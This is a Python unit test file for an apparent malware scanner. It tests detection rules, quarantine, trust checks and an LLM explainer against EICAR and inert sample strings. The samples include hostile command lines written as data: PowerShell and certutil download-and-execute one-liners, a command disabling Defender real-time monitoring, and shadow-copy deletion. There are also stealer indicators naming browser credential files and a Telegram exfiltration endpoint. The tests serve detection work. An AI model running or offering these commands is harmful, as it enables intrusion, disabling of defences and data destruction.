"""Run with:  python -m unittest discover -s tests -v   (from the sentinel folder)

Every test uses harmless data: the EICAR test string, plain text, and inert byte
strings that only *contain* indicator words. No real malware is needed.
"""
import hashlib
import http.server
import json
import os
import pathlib
import sys
import tempfile
import threading
import unittest
from unittest import mock

import numpy as np

ROOT = pathlib.Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from sentinel import features, trust, quarantine as Q, sweep, llm, scanner as S  # noqa: E402
from sentinel.model import MalwareModel  # noqa: E402

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
EICAR_SHA = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"


def fake_pe(extra: b"" = b"") -> bytes:
    """Minimal bytes that start like a PE (enough for YARA's uint16(0)==0x5A4D) plus content."""
    return b"MZ" + b"\x00" * 200 + extra


STEALER = fake_pe(b"\x00".join([b"Login Data", b"Local State", b"logins.json", b"CryptUnprotectData",
                                b"https://api.telegram.org/botX/sendDocument", b"wallet.dat", b"Exodus",
                                b"Electrum", b"discord", b"Local Storage\\leveldb"]))
WEAK = fake_pe(b"\x00".join([b"NtUnmapViewOfSection", b"WriteProcessMemory", b"SetThreadContext", b"ResumeThread"]))


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.home = pathlib.Path(self.tmp.name) / "home"
        self.home.mkdir()

    def tearDown(self):
        self.tmp.cleanup()

    def scanner(self):
        return S.Scanner(self.home, quiet_rules=True)

    def write(self, name, data):
        p = pathlib.Path(self.tmp.name) / name
        p.write_bytes(data)
        return p


class Verdicts(Base):
    def test_eicar_hash_constant_is_correct(self):
        self.assertEqual(hashlib.sha256(EICAR).hexdigest(), EICAR_SHA)

    def test_eicar_confirmed(self):
        self.assertEqual(self.scanner().scan_bytes(EICAR).verdict, "CONFIRMED_MALWARE")

    def test_plain_text_no_threats_not_clean(self):
        v = self.scanner().scan_bytes(b"hello world")
        self.assertEqual(v.verdict, "NO_THREATS_DETECTED")
        self.assertTrue(any("ML classifier unavailable" in r for r in v.reasons))

    def test_stealer_needs_two_layers(self):
        v = self.scanner().scan_bytes(STEALER)
        self.assertEqual(v.verdict, "LIKELY_MALICIOUS")
        self.assertGreaterEqual(len(v.layers), 2)

    def test_single_weak_signal_is_not_malicious(self):
        v = self.scanner().scan_bytes(WEAK)
        self.assertIn(v.verdict, ("INCONCLUSIVE", "SUSPICIOUS"))
        self.assertNotIn(v.verdict, ("LIKELY_MALICIOUS", "CONFIRMED_MALWARE"))

    def test_large_file_is_skipped_not_clean(self):
        p = self.write("big.bin", b"a" * 2048)
        with mock.patch.object(S, "MAX_SIZE", 1024):
            v = self.scanner().scan_path(p)
        self.assertEqual(v.verdict, "SKIPPED")

    def test_blocklist(self):
        (self.home / "blocklist.txt").write_text(hashlib.sha256(b"x").hexdigest() + "\n")
        self.assertEqual(self.scanner().scan_bytes(b"x").verdict, "CONFIRMED_MALWARE")

    def test_cloud_layer_counts(self):
        v = self.scanner().scan_bytes(WEAK, cloud={"malicious": 30, "total": 70})
        self.assertIn("cloud", v.layers)
        self.assertEqual(v.verdict, "LIKELY_MALICIOUS")

    def test_context_layer(self):
        v = self.scanner().scan_bytes(WEAK, context=["starts automatically from temp folder"])
        self.assertIn("context", v.layers)


class TrustIsEvidenceNotOverride(Base):
    def allow(self, data):
        (self.home / "allowlist.txt").write_text(hashlib.sha256(data).hexdigest() + "\n")

    def test_allowlisted_weak_evidence_is_possible_fp(self):
        self.allow(WEAK)
        self.assertEqual(self.scanner().scan_bytes(WEAK).verdict, "POSSIBLE_FALSE_POSITIVE")

    def test_allowlisted_strong_evidence_is_suspicious(self):
        self.allow(STEALER)
        self.assertEqual(self.scanner().scan_bytes(STEALER).verdict, "SUSPICIOUS")

    def test_allowlisted_high_rule_is_suspicious(self):
        self.allow(EICAR)
        self.assertEqual(self.scanner().scan_bytes(EICAR).verdict, "SUSPICIOUS")

    def test_trusted_signer_strong_evidence_is_suspicious(self):
        fake = trust.TrustResult("trusted_signer", "valid signature by Microsoft Corporation", "Microsoft Corporation")
        with mock.patch.object(trust, "evaluate", return_value=fake):
            v = self.scanner().scan_bytes(STEALER)
        self.assertEqual(v.verdict, "SUSPICIOUS")

    def test_invalid_signature_adds_evidence(self):
        bad = trust.TrustResult("invalid_signature", "signature status: HashMismatch")
        with mock.patch.object(trust, "evaluate", return_value=bad):
            v = self.scanner().scan_bytes(WEAK)
        self.assertGreaterEqual(v.score, 2)


class PublisherMatching(unittest.TestCase):
    T = trust.DEFAULT_TRUSTED_PUBLISHERS

    def test_exact(self):
        self.assertEqual(trust.publisher_matches("CN=Microsoft Corporation, O=Microsoft Corporation, C=US", self.T),
                         "Microsoft Corporation")

    def test_substring_rejected(self):
        self.assertIsNone(trust.publisher_matches('CN=Not Microsoft Corporation Ltd, O="Not Microsoft Corporation Ltd"', self.T))
        self.assertIsNone(trust.publisher_matches("CN=Microsoft Corporation Fake, O=Evil LLC", self.T))

    def test_quoted_comma(self):
        self.assertEqual(trust.publisher_matches('CN=Java, O="Oracle America, Inc.", C=US', self.T), "Oracle America, Inc.")


class Features(unittest.TestCase):
    def test_full_entropy_histogram(self):
        self.assertEqual(len(features.byte_entropy_histogram(os.urandom(10000))), 256)

    def test_fixed_dimension(self):
        self.assertEqual(len(features.extract(b"abc")[0]), len(features.extract(STEALER)[0]))

    def test_utf16_strings_found(self):
        _, f = features.extract(fake_pe("Login Data Local State logins.json".encode("utf-16le")))
        self.assertIn("browser_creds", f.string_hits)


W16 = lambda t: t.encode("utf-16le")
BROWSERS = b"\x00".join([b"Google\\Chrome\\User Data", b"Microsoft\\Edge\\User Data",
                          b"BraveSoftware\\Brave-Browser\\User Data", b"Opera Software\\Opera Stable",
                          b"Login Data", b"Network\\Cookies"])
RULE_SAMPLES = {   # inert strings that only exercise the rules
    "PS_Download_Execute_Hidden": b"powershell -w hidden -c \"iex (New-Object Net.WebClient).DownloadString('http://example.invalid/x')\"",
    "PS_AMSI_Or_Defender_Tamper": b"Set-MpPreference -DisableRealtimeMonitoring $true",
    "WSH_Downloader": b'var s=new ActiveXObject("WScript.Shell");var x=new ActiveXObject("MSXML2.XMLHTTP");'
                      b'var st=new ActiveXObject("ADODB.Stream");st.SaveToFile(p);s.Run(p);',
    "Batch_LOLBin_Download_Execute": b"certutil -urlcache -split -f http://example.invalid/a.exe %temp%\\a.exe\r\nstart \"\" %temp%\\a.exe",
    "LNK_Launches_Script_From_Web": b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 68 + W16("powershell.exe -c iwr https://example.invalid/a"),
    "Stealer_AppBound_Encryption_Bypass": b"MZ" + b"\x00" * 100 + BROWSERS + b"\x00app_bound_encrypted_key\x00--remote-debugging-port=9222\x00",
    "Stealer_Multi_Browser_Credential_Sweep": b"MZ" + b"\x00" * 100 + BROWSERS,
    "Ransomware_Shadow_Copy_Wipe": b"Get-WmiObject Win32_ShadowCopy | Remove-WmiObject\r\nwbadmin delete catalog -quiet",
}
LEGIT_LOOKALIKES = {   # must NOT match
    "scoop-style installer": b"irm get.scoop.sh | iex",
    "chocolatey-style installer": b"iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
    "chromium-like binary": b"MZ" + b"\x00" * 100 + b"--remote-debugging-port\x00Local State\x00User Data\x00headless",
    "article about ransomware": b"Ransomware often runs vssadmin delete shadows /all and bcdedit /set {default} recoveryenabled no.",
}


class NewRules(Base):
    def test_each_rule_fires(self):
        eng = self.scanner().sigs
        for rule, data in RULE_SAMPLES.items():
            with self.subTest(rule=rule):
                self.assertIn(rule, [h.rule for h in eng.scan(data)])

    def test_legit_lookalikes_dont_fire(self):
        eng = self.scanner().sigs
        for name, data in LEGIT_LOOKALIKES.items():
            with self.subTest(case=name):
                self.assertEqual([h.rule for h in eng.scan(data)], [])

    def test_abe_bypass_counts_for_stealer_heuristic(self):
        data = fake_pe(b"\x00".join([b"app_bound_encrypted_key", b"Login Data", b"Local State",
                                      b"wallet.dat", b"Exodus", b"api.telegram.org/bot"]))
        v = self.scanner().scan_bytes(data)
        self.assertTrue(any("info-stealer indicator" in r for r in v.reasons))


class ChromiumFalsePositive(Base):
    def test_big_browser_engine_not_flagged_but_padded_stealer_is(self):
        strings = b"\x00".join([b"CryptUnprotectData", b"Login Data", b"Local State", b"Cookies",
                                b"multipart/form-data", b"wallet.dat", b"Exodus", b"discord"])
        engine = fake_pe(os.urandom(51 * 1024 * 1024) + strings)       # large, real content (browser-like)
        v = self.scanner().scan_bytes(engine)
        self.assertFalse(any("info-stealer indicator" in r for r in v.reasons))
        facts = features.extract(fake_pe(strings))[1]
        facts.size, facts.overlay_size = 60 * 2**20, 59 * 2**20       # mostly padding
        self.assertTrue(any("info-stealer" in r for r in S.Scanner._heuristics(facts)))


class Rules(Base):
    def test_broken_user_rule_skipped(self):
        (self.home / "rules").mkdir()
        (self.home / "rules" / "bad.yar").write_text("rule broken { condition: ")
        (self.home / "rules" / "good.yar").write_text('rule my_rule { meta: confidence = "medium" strings: $a = "zzqq" condition: $a }')
        s = self.scanner()
        self.assertEqual(len(s.sigs.skipped), 1)
        self.assertIn("my_rule", [h.rule for h in s.sigs.scan(b"..zzqq..")])

    def test_rule_without_confidence_counts_low(self):
        (self.home / "rules").mkdir()
        (self.home / "rules" / "x.yar").write_text('rule nometa { strings: $a = "zzqq" condition: $a }')
        self.assertEqual(self.scanner().sigs.scan(b"zzqq")[0].confidence, "low")


class Quarantine(Base):
    def verdict_for(self, p):
        return self.scanner().scan_path(p)

    def test_roundtrip(self):
        p = self.write("eicar.com", EICAR)
        v = self.verdict_for(p)
        q = Q.quarantine(p, v, self.home / "q")
        self.assertFalse(p.exists())
        self.assertNotIn(EICAR, q.read_bytes())          # stored encoded, not runnable
        self.assertEqual(Q.restore(v.sha256, self.home / "q"), p)
        self.assertEqual(p.read_bytes(), EICAR)

    def test_refuses_weak_verdict(self):
        p = self.write("t.txt", b"hello")
        with self.assertRaises(Q.QuarantineError):
            Q.quarantine(p, self.verdict_for(p), self.home / "q")

    def test_refuses_changed_file(self):
        p = self.write("eicar.com", EICAR)
        v = self.verdict_for(p)
        p.write_bytes(EICAR + b" ")
        with self.assertRaises(Q.QuarantineError):
            Q.quarantine(p, v, self.home / "q")
        self.assertTrue(p.exists())

    def test_refuses_windows_folder(self):
        win = pathlib.Path(self.tmp.name) / "Windows"; win.mkdir()
        p = win / "eicar.com"; p.write_bytes(EICAR)
        v = self.verdict_for(p)
        with mock.patch.dict(os.environ, {"SystemRoot": str(win)}):
            with self.assertRaises(Q.QuarantineError):
                Q.quarantine(p, v, self.home / "q", force=True)

    def test_restore_never_overwrites(self):
        p = self.write("eicar.com", EICAR)
        v = self.verdict_for(p)
        Q.quarantine(p, v, self.home / "q")
        p.write_bytes(b"new file here")
        with self.assertRaises(Q.QuarantineError):
            Q.restore(v.sha256, self.home / "q")


class Sweep(unittest.TestCase):
    def test_exe_from_command(self):
        with mock.patch.dict(os.environ, {"SystemRoot": r"C:\Windows"}):
            self.assertEqual(sweep.exe_from_command(r'"C:\Program Files\App\app.exe" --bg'), r"C:\Program Files\App\app.exe")
            self.assertEqual(sweep.exe_from_command(r"C:\Tools\x.exe /silent"), r"C:\Tools\x.exe")
            self.assertEqual(sweep.exe_from_command(r"\SystemRoot\System32\drivers\x.sys"), r"C:\Windows\System32\drivers\x.sys")
            self.assertEqual(sweep.exe_from_command(r"\??\C:\drv\y.sys"), r"C:\drv\y.sys")
            self.assertEqual(sweep.exe_from_command(r"System32\svchost.exe -k netsvcs"), r"C:\Windows\System32\svchost.exe")

    def test_processes_collector_runs(self):
        self.assertTrue(len(sweep.processes()) > 0)


class Training(Base):
    def data(self, n=600, seed=0):
        rng = np.random.default_rng(seed)
        d = len(features.extract(b"x")[0])
        X = rng.normal(size=(n, d)).astype(np.float32)
        y = (rng.random(n) < 0.5).astype(int)
        X[y == 1, :5] += 2.5
        H = np.array([f"{i:064x}" for i in range(n)])
        T = np.arange(n, dtype=float)
        return X, y, H, T

    def test_dedupe_and_measured_report(self):
        X, y, H, T = self.data()
        H[1] = H[0]; y[1] = 1 - y[0]          # conflicting duplicate -> both dropped
        H[3] = H[2]; y[3] = y[2]              # plain duplicate -> one dropped
        m = MalwareModel.train(X, y, H, T, split="time", log=lambda *a: None)
        r = m.report
        self.assertEqual(r.n_train + r.n_calibration + r.n_test, len(y) - 3)
        self.assertGreater(r.auc, 0.8)
        self.assertLessEqual(r.n_test, len(y) * 0.16)

    def test_feature_version_mismatch_disables_model(self):
        X, y, H, T = self.data()
        m = MalwareModel.train(X, y, H, T, log=lambda *a: None)
        m.feature_version = 1
        m.save(self.home / "model")
        s = self.scanner()
        self.assertIsNone(s.model)
        self.assertIn("retrain", s.model_problem)


class _Mock(http.server.BaseHTTPRequestHandler):
    last = b""
    reply = {}
    status = []      # queue of HTTP status codes to return before succeeding
    calls = []

    def do_POST(self):
        _Mock.last = self.rfile.read(int(self.headers["Content-Length"]))
        _Mock.calls.append(json.loads(_Mock.last))
        if _Mock.status:
            self.send_response(_Mock.status.pop(0)); self.end_headers(); self.wfile.write(b"{}"); return
        out = json.dumps({"message": {"content": json.dumps(_Mock.reply)}}).encode()
        self.send_response(200); self.end_headers(); self.wfile.write(out)

    def log_message(self, *a):
        pass


class AIExplainer(Base):
    @classmethod
    def setUpClass(cls):
        cls.srv = http.server.HTTPServer(("127.0.0.1", 0), _Mock)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.host = f"http://127.0.0.1:{cls.srv.server_port}"

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def test_ai_cannot_clear_malware_and_sees_no_file_content(self):
        _Mock.reply = {"summary": "fine", "likely_behavior": [], "false_positive_likelihood": "high",
                       "false_positive_reasoning": "", "recommended_action": "no_action"}
        p = self.write("evil_name.exe", STEALER)
        v = self.scanner().scan_path(p)
        e = llm.explain(v, host=self.host)
        self.assertEqual(e.recommended_action, "review_manually")
        self.assertEqual(v.verdict, "LIKELY_MALICIOUS")       # verdict untouched
        for leak in (b"telegram.org", b"evil_name", b"Login Data", b"wallet.dat"):
            self.assertNotIn(leak, _Mock.last)

    def test_model_not_installed_message(self):
        _Mock.status = [404]
        e = llm.explain(self.scanner().scan_bytes(b"x"), host=self.host)
        self.assertIn("ollama pull", e.error)       # 0.3 wrongly said "can't reach Ollama"

    def test_schema_and_think_sent_and_400_retry(self):
        _Mock.reply = {"summary": "ok", "likely_behavior": [], "false_positive_likelihood": "low",
                       "false_positive_reasoning": "", "recommended_action": "no_action"}
        _Mock.calls = []; _Mock.status = [400]      # model rejects the think option
        e = llm.explain(self.scanner().scan_bytes(b"x"), host=self.host)
        self.assertIsNone(e.error)
        self.assertEqual(_Mock.calls[0]["think"], False)
        self.assertIsInstance(_Mock.calls[0]["format"], dict)    # JSON schema, not just "json"
        self.assertNotIn("think", _Mock.calls[1])

    def test_ollama_down(self):
        e = llm.explain(self.scanner().scan_bytes(b"x"), host="http://127.0.0.1:1")
        self.assertIsNotNone(e.error)


if __name__ == "__main__":
    unittest.main()
